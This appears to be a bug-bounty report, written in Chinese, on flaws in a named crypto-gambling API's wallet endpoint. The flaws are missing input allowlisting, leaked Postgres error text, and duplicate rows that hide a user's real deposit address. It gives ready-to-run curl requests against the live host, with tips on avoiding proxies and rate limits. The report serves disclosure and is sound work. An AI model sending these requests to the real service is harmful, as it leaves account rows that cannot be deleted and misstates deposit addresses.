# Whale.io api.whale.io POST /wallets：无币种/网络白名单任意建行 + Postgres 报错回显 + 新行遮蔽真实充值地址

## 结论（一屏版）
- `POST /wallets` 对 `currency`/`network` 完全不做白名单校验：任意 pair（FOO/BAR、WHALE/WHALE）都 201 原样落库；对照路由 `POST /wallets/create` 同 payload 返回 400 enum 校验错误——白名单只挂在 /wallets/create 一个路由上。
- 缺字段时 500 回显 Postgres 原始错误，泄露表名 `user_wallets` 与列约束。
- 无 (user, currency, network) 唯一约束：同一 pair 可重复插入；`GET /wallets` 按 max(id) 选行，新插入的空地址行会**顶掉真实充值地址行**，且 `DELETE /wallets`、`/wallets/{id}` 均 400 无法清理 → 充值地址展示/监控错配（功能风险）。
- 实测**不产生任何余额变化**，不构成直接资金面利用（定级 low）。不要试图沿此路"刷余额"。

## 前置条件
1. 任一有效玩家会话 Cookie `token_v2=<session JWT>`（自助注册或受控账号即可，受控账号 21400253）。
2. 固定请求头：`X-Device: WEB`、`X-Lang: en`、`Content-Type: application/json`。
3. 直连 api.whale.io：curl 加 `--noproxy '*'`（或 python requests `trust_env=False`）——走代理会落到不同 CF 边缘导致回显不一致；串行 ≥1.5s/请求防边缘 429。

## 复现步骤（四步 + 对照）

### 1) 缺字段 → Postgres 原始错误回显（表结构泄露）
```
curl -s --noproxy '*' -X POST 'https://api.whale.io/wallets' \
  -H "Cookie: token_v2=<session JWT>" -H 'X-Device: WEB' -H 'X-Lang: en' \
  -H 'Content-Type: application/json' \
  -d '{"currency":"USDT"}'
```
判据：HTTP 500 + `{"message":"null value in column \"currency\" of relation \"user_wallets\" violates not-null constraint"}`
→ 泄露表名 `user_wallets`、列名 `currency`、NOT NULL 约束（未捕获 DB 异常原文外带）。

### 2) 任意币种/网络 pair 落库（白名单缺失）
```
curl -s --noproxy '*' -X POST 'https://api.whale.io/wallets' \
  -H "Cookie: token_v2=<session JWT>" -H 'X-Device: WEB' -H 'X-Lang: en' \
  -H 'Content-Type: application/json' \
  -d '{"currency":"FOO","network":"BAR"}'
```
判据：HTTP 201 + 自增新 id + `"depositAddress":null`：
`{"id":6920002,"currency":"FOO","network":"BAR","depositAddress":null,"withdrawalAddress":null,"default":false}`
（`{"currency":"WHALE","network":"WHALE"}` 同样 201，id=6920001。）

### 3) 重复建行 → 无唯一约束 + 遮蔽真实充值地址
先记下基线：`GET /wallets` 中 USDT/TRC-20 真实行 `id=6919594, depositAddress=TQc1ZVdaf9jsFEXg33EuyJjT8gdBu6hNPh`。
```
curl -s --noproxy '*' -X POST 'https://api.whale.io/wallets' \
  -H "Cookie: token_v2=<session JWT>" -H 'X-Device: WEB' -H 'X-Lang: en' \
  -H 'Content-Type: application/json' \
  -d '{"currency":"USDT","network":"TRC-20"}'
```
判据：201 `{"id":6920000,...,"depositAddress":null}`（同 pair 二次插入成功 = 无唯一约束）。
随后 `GET /wallets`：USDT/TRC-20 行变成 `id=6920000, depositAddress=""`，真实地址行 6919594 从列表消失；**同一时刻** `POST /wallets/create` 仍返回旧行 `id=6919594, depositAddress=TQc1...` → 两个读口径分裂（GET 取 max(id)，/create 取原行）。

### 4) 对照组（证明白名单只挂在 /wallets/create）
```
curl -s --noproxy '*' -X POST 'https://api.whale.io/wallets/create' \
  -H "Cookie: token_v2=<session JWT>" -H 'X-Device: WEB' -H 'X-Lang: en' \
  -H 'Content-Type: application/json' \
  -d '{"currency":"FOO","network":"BAR"}'
```
判据：HTTP 400 `body/currency must be equal to one of the allowed values`（同一非法 pair 在对照路由被 enum 白名单拦下）。

### 清理（不可行，注意污染）
`DELETE /wallets` 与 `DELETE /wallets/6920000` 均返回 400 Bad request——插入的空地址行**删不掉**，该账号 GET /wallets 的充值地址展示会持续被遮蔽。测试务必用一次性受控小号，别用需要继续收款/继续测试的账号。

## 判据汇总
| 现象 | 结论 |
|---|---|
| 任意 pair → 201 + 新自增 id + depositAddress:null | 白名单缺失、任意建行成立 |
| 500 + `of relation "user_wallets" violates not-null constraint` | Postgres 原始错误回显、表结构泄露 |
| 同 pair 再插 → 201 新 id；GET /wallets 行 id 更新且地址变空 | 无唯一约束 + 行遮蔽成立 |
| /wallets/create 同 payload → 400 enum | 防护只存在于 /wallets/create |

## 失败/误判常见原因
- `token_v2` 过期 → 全部 401：先 `GET /wallets` 验会话再继续。
- 走系统代理 → 落到不同 CF 边缘，回显形态漂移：必须 `--noproxy '*'` 直连。
- 请求过快 → 边缘 429：串行 ≥1.5s。
- 201 后看不到遮蔽：确认 GET /wallets 与 POST /wallets/create 是两套取行口径，必须两个都看才能证明分裂。
- 想把本条升级成资金面（改余额/伪造充值）：实测无任何余额变化，此路不通，如实按 low 报 broken-input-validation + info-disclosure。